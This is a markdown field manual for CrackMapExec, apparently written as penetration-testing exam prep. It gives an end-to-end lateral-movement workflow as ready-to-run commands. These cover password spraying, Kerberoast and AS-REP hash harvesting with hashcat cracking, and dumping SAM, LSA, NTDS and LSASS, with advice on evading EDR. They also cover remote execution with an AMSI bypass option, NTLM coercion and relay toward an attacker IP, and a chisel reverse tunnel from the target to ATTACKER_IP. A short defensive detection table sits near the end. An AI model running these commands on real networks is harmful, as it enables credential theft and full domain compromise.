# CrackMapExec (CME) — The Ultimate Lateral Movement Field Manual

> [!TLDR]
> **WHEN:** You need absolute, exhaustive control over network lateral movement, enumeration, and exploitation across SMB, WinRM, MSSQL, LDAP, SSH, RDP, and FTP.
>
> **FLOW:** CONNECT → ENUMERATE → SPRAY/AUTHENTICATE → HARVEST (ASREP/KERB/GPP) → EXECUTE/DUMP → COERCE/ESCALATE → EXPORT/CMEDB → CLEANUP
>
> **PRIMARY CHECKS:** `cme smb <target>` → `--gen-relay-list` → `--no-bruteforce` → `--asreproast` → `cmedb`
>
> **GOAL:** Map every host, validate every credential, dump every secret, and exploit every misconfiguration at scale using the exact syntax and flags documented in official CME methodologies. **Nothing is omitted.**

---

## 🎯 OBJECTIVE

Provide a 100% comprehensive, exhaustively detailed reference for CrackMapExec. This manual integrates **every single protocol, flag, module, and database command** from the official CME cheatsheet into a tactical, step-by-step operational workflow. If it is in CME, it is in this manual.

---

# 🔎 01 — DISCOVERY & CORE SYNTAX

## Automated

```bash
# Basic Host Discovery (OS version, SMB version, IP, Signing status)
cme smb <target>

# Generate Relay List (Maps network, saves ONLY hosts that don't require SMB signing)
cme smb <target> --gen-relay-list output.txt
```

## Manual

### Target & Protocol Formats
```bash
# Protocols: smb, winrm, mssql, ldap, ssh, rdp, ftp
# Targets: DNS name, IP, CIDR range, or file with IPs/DNSs
cme <protocol> <target>
```

### Authentication Mechanics
```bash
# User can be a name, list, or file. Password/Hash can be plaintext, list, or file.
cme <protocol> <target> -u <username> -p <password>
cme <protocol> <target> -u <username> -H <NTLM_HASH>

# Testing anonymous logon
cme smb <target> -u 'nop' -p ''

# Force domain name (Add to all commands if you want to force the domain)
cme smb <target> -u <u> -p <p> -d <domain>

# Local authentication (Bypasses default domain controller check)
cme smb <target> -u <u> -p <p> --local-auth

# Kerberos Authentication (Requires FQDN)
cme smb <target_fqdn> -u <u> --kerberos   # OR -k
cme smb <target_fqdn> --use-kcache        # Use ccache file for Kerberos auth
cme smb <target_fqdn> -u <u> --aesKey <AES_128/AES_256> # Use AES hashes

# Custom Protocol Port
cme smb <target> --port 44445
```

### Exporting Output
```bash
# Export output into a JSON format
cme <protocol> <target> <options> --export $(pwd)/output.txt

# Format output to use with jq application (Fixes single quotes to double quotes)
sed -i "s/'/\"/g" <output_export>

# Alternative if a command doesn't support export: redirect to file
cme <protocol> <target> <options> > output.txt
```

> [!CHECK]  
> **CME Output Color Legend (MEMORIZE THIS):**
> - 🟢 **Green `[+]`**: The username and the password is **valid**.
> - 🔴 **Red `[-]`**: The username or the password is **invalid**.
> - 🟣 **Magenta `(Pwn3d!)`**: The username and password are valid, **AND** we are administrators on the target machine, or we have high privileges over the target protocol. **This is your trigger for dumping and execution.**
> 
> **Critical Spraying Flags:**
> - `--continue-on-success`: By default, CME exits after a successful login. This forces it to continue spraying.
> - `--no-bruteforce`: **ONLY** useful when `-u` and `-p` are both files. By default, CME tests each user with *all* passwords (Cartesian product). This flag tests *one password per user line by line*, preventing catastrophic account lockouts.

---

# 🧭 02 — DECISION TREE

```text
                     TARGET SUBNET IDENTIFIED
                          │
                          ▼
                 Run basic CME enumeration & gen-relay-list
                          │
                          ▼
                 Do we have valid credentials?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Password Spray   Are we (Pwn3d!)?
              (--no-bruteforce)    │           │
                    │             YES          NO
                    ▼              │           │
              Valid creds found?   ▼           ▼
                    │         Dump Secrets   Enumerate Shares/
                   YES         (SAM/LSA/NTDS) Users/RID Brute
                    │              │           │
                    └──────┬───────┴─────┬─────┘
                           ▼             ▼
                     Execute Remote   Hunt for 
                     Commands (-x/-X)  Weaknesses
                           │             │
                           └──────┬──────┘
                                  ▼
                            Run AD Modules
                         (LAPS, Kerberoast, GPP, MSSQL)
                                  │
                                  ▼
                            Steal Hashes & Coerce
                         (Slinky, Drop-SC, Responder)
                                  │
                                  ▼
                            Export to CMEDB & Cleanup
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Authentication & Password Spraying

> [!WHEN]  
> You have a list of usernames and passwords (or hashes) and need to validate them without triggering account lockouts.

### EXPLOIT
```bash
# Standard Domain Authentication
cme smb <target> -u <u> -p/-H <p>/<H>

# Continue spraying even if a valid credential is found
cme smb <target> -u <u> -p <p> --continue-on-success

# Safe Password Spraying (Tests one password per user line-by-line)
cme smb <target> -u <u_file> -p <p_file> --no-bruteforce
```

---

## Attack Vector 2 — Exhaustive Enumeration

> [!WHEN]  
> You have valid credentials and need to map the network, users, shares, and policies.

### SMB ENUMERATION
```bash
cme smb <target> -u <u> -p <p> --sessions             # Enumerate active sessions
cme smb <target> -u <u> -p <p> --shares               # Enumerate permissions on all shares
cme smb <target> -u <u> -p <p> --disks                # Enumerate disks on the target
cme smb <target> -u <u> -p <p> --computers            # Enumerate computers on the target domain
cme smb <target> -u <u> -p <p> --loggedon-users       # Enumerate logged users on the target
cme smb <target> -u <u> -p <p> --users                # Enumerate domain users on the target
cme smb <target> -u <u> -p <p> --rid-brute [MAX_RID]  # Enumerate users by bruteforcing RID (Default: 4000)
cme smb <target> -u <u> -p <p> --groups               # Enumerate domain groups
cme smb <target> -u <u> -p <p> --local-group          # Enumerate local groups
cme smb <target> -u <u> -p <p> --pass-pol             # Enumerate Password policy of the domain
cme smb <target> -u <u> -p <p> --wmi "<QUERY>"        # Issue specified WMI query
cme smb <target> -u <u> -p <p> --wmi-namespace "<NS>" # WMI Namespace (default: root\cimv2)
```

### LDAP ENUMERATION
```bash
cme ldap <target> -u <u> -p <p> --users                   # Enumerate enabled domain users
cme ldap <target> -u <u> -p <p> --groups                  # Enumerate domain groups
cme ldap <target> -u <u> -p <p> --password-not-required   # Get list of users with flag PASSWD_NOTREQD
cme ldap <target> -u <u> -p <p> --trusted-for-delegation  # Get users/computers with flag TRUSTED_FOR_DELEGATION
cme ldap <target> -u <u> -p <p> --admin-count             # Get objects that had the value adminCount=1
cme ldap <target> -u <u> -p <p> --get-sid                 # Get domain sid
cme ldap <target> -u <u> -p <p> --gmsa                    # Enumerate GMSA passwords
```

### RDP ENUMERATION
```bash
cme rdp <target> -u <u> -p <p> --nla-screenshot           # If NLA is disabled, screenshot the login prompt
cme rdp <target> -u <u> -p <p> --screenshot               # Screenshot RDP if connection success
cme rdp <target> -u <u> -p <p> --screentime <SECONDS>     # Time to wait for desktop image
cme rdp <target> -u <u> -p <p> --res "WIDTHxHEIGHT"       # Resolution (Default: "1024x768")
```

---

## Attack Vector 3 — Finding Accounts & Hash Harvesting

> [!WHEN]  
> You need to find crackable hashes or plaintext passwords hidden in AD or SYSVOL.

### ASREPRoasting & Kerberoasting
```bash
# Retrieve Kerberos 5 AS-REP etype 23 hash of users without pre-authentication required
cme ldap <target_fqdn> -u <u> -p <p> --asreproast asreproast.out

# Retrieve Kerberos 5 TGS-REP etype 23 hash using Kerberoasting technique
cme ldap <target_fqdn> -u <u> -p <p> --kerberoasting kerberoasting.out

# CRACKING COMMANDS (Hashcat)
hashcat -m 18200 asreproast.out /usr/share/wordlists/rockyou.txt --force
hashcat -m 13100 kerberoasting.out /usr/share/wordlists/rockyou.txt --force
```

### Domain Enumeration Modules
```bash
# Retrieves plaintext passwords pushed through Group Policy Preferences (GPP)
cme smb <target> -u <u> -p <p> -M gpp_password

# Searches DC for registry.xml to find autologin information (username/password)
cme smb <target> -u <u> -p <p> -M gpp_autologin
```

### Advanced AD Modules
```bash
# Retrieve all computers an account has access to read (LAPS passwords)
cme ldap <target> -u <u> -p <p> -M laps

# Get the machine account quota for a user
cme ldap <target> -u <u> -p <p> -M maq

# Read all ACEs of the target account
cme ldap <target> -u <u> -p <p> -M daclread -o TARGET=<username> ACTION=read

# Read all objects with DCSync privileges
cme ldap <target> -u <u> -p <p> -M daclread -o TARGET_DN=<DN> ACTION=read RIGHTS=DCSync

# Get DNS and IP information
cme ldap <target> -u <u> -p <p> -M get-network -o ALL=true
```

---

## Attack Vector 4 — File Operations & Share Hunting

> [!WHEN]  
> You need to search remote shares for sensitive files or download/upload data.

### EXPLOIT
```bash
# Search in a remote share for a pattern
cme smb <target> -u <u> -p <p> --spider <share_name> --pattern  "txt"

# Search in a remote share using regular expression
cme smb <target> -u <u> -p <p> --spider <share_name> --regex "pass|cred"

# Enable content search (Combine with --pattern or --regex)
cme smb <target> -u <u> -p <p> --spider <share_name> --content

# Get/Put files via SMB
cme smb <target> -u <u> -p <p> --share <share_name> --get-file <remote> <local>
cme smb <target> -u <u> -p <p> --share <share_name> --put-file <local> <remote>

# Spider Plus Module (Creates file containing shares/files info)
cme smb <target> -u <u> -p <p> -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL

# DANGER/REWARD: Download all files from all shared folders
cme smb <target> -u <u> -p <p> -M spider_plus -o READ_ONLY=false
```

---

## Attack Vector 5 — Remote Command Execution

> [!WHEN]  
> You have `(Pwn3d!)` and need to execute payloads or establish tunnels.

### EXPLOIT
```bash
# Execute CMD on the target (SMB)
cme smb <target> -u <u> -p <p> -x <command>

# Execute Powershell on the target (SMB)
cme smb <target> -u <u> -p <p> -X <command>

# Execute via WinRM protocol
cme winrm <target> -u <u> -p <p> -x <command>   # CMD
cme winrm <target> -u <u> -p <p> -X <command>   # Powershell

# Execute via SSH (Password or Private Key)
cme ssh <target> -u <u> -p <p> -x <command>
cme ssh <target> -u <u> -p <p> --key-file <KEY_FILE> -x <command>

# Change Execution Method (Default: wmiexec. Options: smbexec, atexec)
cme smb <target> -u <u> -p <p> -x <command> --exec-method <EXEC_METHOD>

# AMSI Bypass (Provide file with custom AMSI bypass script)
cme smb <target> -u <u> -p <p> -X <command> --amsi-bypass <FILE>
```

---

## Attack Vector 6 — Extracting Secrets

> [!WHEN]  
> You have `(Pwn3d!)` and need to dump local or domain credentials.

### EXPLOIT
```bash
# Dump Local SAM and LSA
cme smb <target> -u <u> -p <p> --sam
cme smb <target> -u <u> -p <p> --lsa

# Dump NTDS.dit on Domain Controller
cme smb <target> -u <u> -p <p> --ntds        # Using drsuapi method
cme smb <target> -u <u> -p <p> --ntds vss    # Using the VSS method

# Dump LSASS Process Memory (Choose based on EDR evasion)
cme smb <target> -u <u> -p <p> -M lsassy       # Dump with lsassy
cme smb <target> -u <u> -p <p> -M procdump     # Dump with procdump
cme smb <target> -u <u> -p <p> -M handlekatz   # Dump with handlekatz
cme smb <target> -u <u> -p <p> -M nanodump     # Dump with nanodump
```

---

## Attack Vector 7 — Stealing Hashes & Coercion

> [!WHEN]  
> You need to capture NTLMv2 hashes from the network or coerce authentication.

### EXPLOIT
```bash
# Slinky Module (Creates LNK files with UNC path to your SMB server in writable shares)
cme smb <target> -u <u> -p <p> -M slinky -o SERVER=<YOUR_IP> NAME=<LNK_filename>

# Attacker Side: Start Responder
sudo responder -I tun0

# Attacker Side: Relay NTLMv2
ntlmrelayx.py -t <target> -smb2support --no-http

# CLEANUP Slinky
cme smb <target> -u <u> -p <p> -M slinky -o SERVER=<YOUR_IP> NAME=<LNK_filename> CLEAN=YES

# Drop-SC Module (Creates .searchConnector-ms with UNC path)
cme smb <target> -u <u> -p <p> -M drop-sc -o URL=\\\\<YOUR_IP>\\secret SHARE=<shared_folder> FILENAME=<filename>

# CLEANUP Drop-SC
cme smb <target> -u <u> -p <p> -M drop-sc -o CLEANUP=True FILENAME=<filename>
```

---

## Attack Vector 8 — MSSQL Attacks

> [!WHEN]  
> You have MSSQL credentials and need to execute commands or escalate to sysadmin.

### EXPLOIT
```bash
# Perform an SQL Query
cme mssql <target> -u <u> -p <p> -q "<SQL_QUERY>"

# Execute Windows command (Requires xp_cmdshell)
cme mssql <target> -u <u> -p <p> -x "<command>"

# Enumerate MSSQL privileges to scale to sysadmin
cme mssql <target> -u <u> -p <p> -M mssql_priv

# Exploit MSSQL privileges to scale to sysadmin
cme mssql <target> -u <u> -p <p> -M mssql_priv -o ACTION=privesc

# Rollback user's privileges to standard user
cme mssql <target> -u <u> -p <p> -M mssql_priv -o ACTION=rollback

# MSSQL File Operations
cme mssql <target> -u <u> -p <p> --share <share> --get-file <remote> <local>
cme mssql <target> -u <u> -p <p> --share <share> --put-file <local> <remote>
```

---

## Attack Vector 9 — Vulnerability Scanning

> [!WHEN]  
> You need to quickly identify unpatched systems or specific AD misconfigurations.

### EXPLOIT
```bash
# Show options for ANY module
cme <protocol> -M <module_name> --options

# Check if DC is vulnerable to Zerologon (CVE-2020-1472)
cme smb <target> -M Zerologon

# Check if DC is vulnerable to PetitPotam
cme smb <target> -M PetitPotam

# Check if target is vulnerable to MS17-010 (EternalBlue)
cme smb <target> -M ms17-010

# Check if DC is vulnerable to NoPac (CVE-2021-42278 / CVE-2021-42287)
cme smb <target> -u <u> -p <p> -M nopac

# Check if DC is vulnerable to DFSCoerce
cme smb <target> -u <u> -p <p> -M dfscoerce

# Check if target is vulnerable to ShadowCoerce
cme smb <target> -u <u> -p <p> -M shadowcoerce
```

---

## Attack Vector 10 — Pivoting (Proxychains & Chisel)

> [!WHEN]  
> You need to tunnel traffic through the compromised host.

### Method 1: Attack Host as Chisel Server
```bash
# Attacker: Start chisel server in reverse mode
chisel server --reverse

# Target (via CME): Connect as client, exposing SOCKS
cme smb <target> -u <u> -p <p> -x "C:\Windows\Temp\chisel.exe client <ATTACKER_IP>:8080 R:socks"
```

### Method 2: Target Machine as Chisel Server
```bash
# Target (via CME): Start chisel server with SOCKS5
cme smb <target> -u <u> -p <p> -x "C:\Windows\Temp\chisel.exe server --socks5"

# Attacker: Connect as client
chisel client <TARGET_IP>:8080 socks
```

---

## Attack Vector 11 — KeePass & RDP Management

> [!WHEN]  
> You need to target specific applications or toggle remote access.

### EXPLOIT
```bash
# Locate KeePass configuration file
cme smb <target> -u <u> -p <p> -M keepass_discover

# Perform chain attack to obtain KeePass database
cme smb <target> -u <u> -p <p> -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH=<PATH>

# Enable or Disable RDP
cme smb <target> -u <u> -p <p> -M rdp -o ACTION=enable
cme smb <target> -u <u> -p <p> -M rdp -o ACTION=disable
```

---

# 🗃️ 04 — CMEDB MANAGEMENT

> [!WARNING]  
> CMEDB is critical for tracking pivoted credentials and hosts across long engagements. Always export your data.

```bash
# Workspace Management
workspace list             # List workspaces
workspace <workspace>      # Switch to specific workspace

# Protocol Database Access
proto <protocol>           # Access protocol database (e.g., proto smb)

# Credential Management
creds                      # Display plaintext and hashes for specific protocol
creds plaintext            # Display ONLY plaintext credentials
creds hash                 # Display ONLY hash credentials
creds <username>           # Display credentials for specific user
creds add                  # Manually add a user
creds remove               # Manually remove a user

# Host & Share Management
hosts                      # Display computers we have gained access to
shares                     # Display shared folder information

# Exporting Data
export creds <simple/detailed> <filename>        # Export credentials
export shares <simple/detailed> <filename>       # Export shared folders
export local_admins <simple/detailed> <filename> # Export Local Admins info
```

---

# 🧪 05 — VERIFICATION

After executing CME modules:

```bash
# 1. Check CMEDB for newly captured hashes
cmedb > proto smb > creds hash

# 2. Verify downloaded files from spider_plus
ls -la ~/.cme/spider_plus/

# 3. Verify remote command execution success
# Look for the command output in the CME terminal or check CMEDB 'exec' logs
```

> [!SUCCESS]  
> Expected: `(Pwn3d!)` indicators, extracted NTDS.dit hashes, captured NTLMv2 hashes in Responder, or successful execution of reverse shells.

---

# 🧹 06 — CLEANUP

> [!WARNING]  
> CME leaves artifacts. Coercion modules and uploaded binaries must be cleaned to maintain operational security.

```bash
# 1. Clean Slinky LNK files
cme smb <target> -u <u> -p <p> -M slinky -o SERVER=<YOUR_IP> NAME=<LNK_filename> CLEAN=YES

# 2. Clean SearchConnector-ms files
cme smb <target> -u <u> -p <p> -M drop-sc -o CLEANUP=True FILENAME=<filename>

# 3. Rollback MSSQL privileges if exploited
cme mssql <target> -u <u> -p <p> -M mssql_priv -o ACTION=rollback

# 4. Remove uploaded tools (Chisel, nanodump, etc.)
cme smb <target> -u <u> -p <p> -x "del C:\Windows\Temp\chisel.exe"
```

---

# 🗺️ 07 — EXAM MENTAL MODEL

```text
COMPREHENSIVE CME WORKFLOW
│
├── 1. CONNECT & ENUMERATE
│    └── cme smb <target> → cme smb <target> --gen-relay-list
│
├── 2. AUTHENTICATE / SPRAY
│    └── cme smb <target> -u users.txt -p pass.txt --no-bruteforce -d <domain>
│
├── 3. HUNT FOR (Pwn3d!)
│    ├── YES → Dump: --sam, --lsa, --ntds, -M nanodump
│    └── NO  → Enum: --shares, --rid-brute, -M spider_plus, -M gpp_password
│
├── 4. HARVEST HASHES
│    └── cme ldap <FQDN> → --kerberoasting, --asreproast → hashcat -m 13100/18200
│
├── 5. EXECUTE & PIVOT
│    └── cme smb <target> -x/-X <command> → Deploy Chisel → Proxychains
│
├── 6. MANAGE DATA
│    └── cmedb → workspace <name> → export creds detailed /tmp/creds.json
│
└── 7. CLEANUP
     └── -M slinky CLEAN=YES → Delete binaries → Exit
```

---

# ⚡ 08 — QUICK REFERENCE

| Goal               | Exact Command Syntax                                                        |
| ------------------ | --------------------------------------------------------------------------- |
| **Anonymous Auth** | `cme smb <target> -u 'nop' -p ''`                                           |
| **Hash Auth**      | `cme smb <target> -u <user> -H <NTLM_HASH>`                                 |
| **Kerberos Auth**  | `cme smb <FQDN> -u <user> --kerberos`                                       |
| **Safe Spray**     | `cme smb <target> -u <users> -p <passs> --no-bruteforce`                    |
| **Continue Spray** | `cme smb <target> -u <user> -p <pass> --continue-on-success`                |
| **RID Brute**      | `cme smb <target> -u <user> -p <pass> --rid-brute 5000`                     |
| **Spider Plus**    | `cme smb <target> -u <user> -p <pass> -M spider_plus -o READ_ONLY=false`    |
| **CMD Exec**       | `cme smb <target> -u <user> -p <pass> -x "whoami"`                          |
| **PS Exec**        | `cme smb <target> -u <user> -p <pass> -X "Get-Process"`                     |
| **Exec Method**    | `cme smb <target> -u <user> -p <pass> -x "whoami" --exec-method smbexec`    |
| **Dump NTDS**      | `cme smb <DC_IP> -u <user> -p <pass> --ntds vss`                            |
| **Dump LSASS**     | `cme smb <target> -u <user> -p <pass> -M nanodump`                          |
| **Kerberoast**     | `cme ldap <FQDN> -u <user> -p <pass> --kerberoasting out.txt`               |
| **ASREPRoast**     | `cme ldap <FQDN> -u <user> -p <pass> --asreproast out.txt`                  |
| **Hashcat Kerb**   | `hashcat -m 13100 out.txt /usr/share/wordlists/rockyou.txt --force`         |
| **Hashcat ASREP**  | `hashcat -m 18200 out.txt /usr/share/wordlists/rockyou.txt --force`         |
| **MSSQL Privesc**  | `cme mssql <target> -u <user> -p <pass> -M mssql_priv -o ACTION=privesc`    |
| **Export JSON**    | `cme smb <target> ... --export $(pwd)/out.txt && sed -i "s/'/\"/g" out.txt` |
| **Clean Slinky**   | `cme smb <target> ... -M slinky -o SERVER=IP NAME=file.lnk CLEAN=YES`       |

---

# 🛡️ 09 — DEFENSIVE NOTES

| Attack Vector | Detection Signature | Mitigation |
|---|---|---|
| **Password Spraying** | Spike in Event ID 4625 (Failed) followed by 4624 (Success) across multiple accounts. | Enforce account lockout; monitor distributed auth attempts. |
| **SMB Relay / Coercion** | Event ID 4624 (Logon Type 3) with NTLM from internal IPs; Responder/Slinky artifacts. | Enforce SMB Signing; disable NTLM; disable LLMNR/NetBIOS. |
| **LSASS Dumping** | Sysmon Event ID 10 (ProcessAccess) targeting `lsass.exe` by unknown processes. | Deploy EDR with behavioral LSASS protection; restrict `SeDebugPrivilege`. |
| **NTDS Extraction** | Event ID 4662 (Directory Service Access) for `DS-Replication-Get-Changes` by non-DC accounts. | Monitor DCSync activity; restrict replication rights strictly to DCs. |
| **CME Execution** | Sysmon Event ID 1 showing `wmiexec`, `smbexec`, or `atexec` spawning `cmd.exe`/`powershell.exe`. | Monitor for anomalous child processes of `svchost.exe` or `wmiprvse.exe`. |
| **Kerberoasting** | Event ID 4769 with RC4 (0x17) encryption or pre-auth disabled flags. | Enforce AES Kerberos encryption; use 25+ char passwords for SPN accounts. |

---

# 🧠 10 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the network is flat."**  
> The vulnerability is **the combination of weak credentials, excessive privileges, and legacy authentication protocols that allow a single tool to automate the compromise of an entire domain.**

> [!TLDR]  
> **1. Enumerate targets → 2. Spray safely (`--no-bruteforce`) → 3. Hunt for `(Pwn3d!)` → 4. Harvest Hashes (`--asreproast`, `--kerberoasting`) → 5. Dump secrets (`-M nanodump`, `--ntds`) → 6. Exploit AD (`-M laps`, `-M daclread`) → 7. Export CMEDB (with `sed` fix) → 8. Clean up artifacts.**

> [!WARNING]  
> **CME is inherently noisy.** Password spraying without `--no-bruteforce` *will* lock out accounts. Modules like `procdump` or `slinky` generate massive forensic footprints. Always prefer evasive modules (`nanodump`, `lsassy`), use `--exec-method` wisely, and clean up coercion files (`CLEAN=YES`) before exiting. Export your `cmedb` data regularly, as local database corruption can result in total loss of captured credentials. **Leave no detail behind.**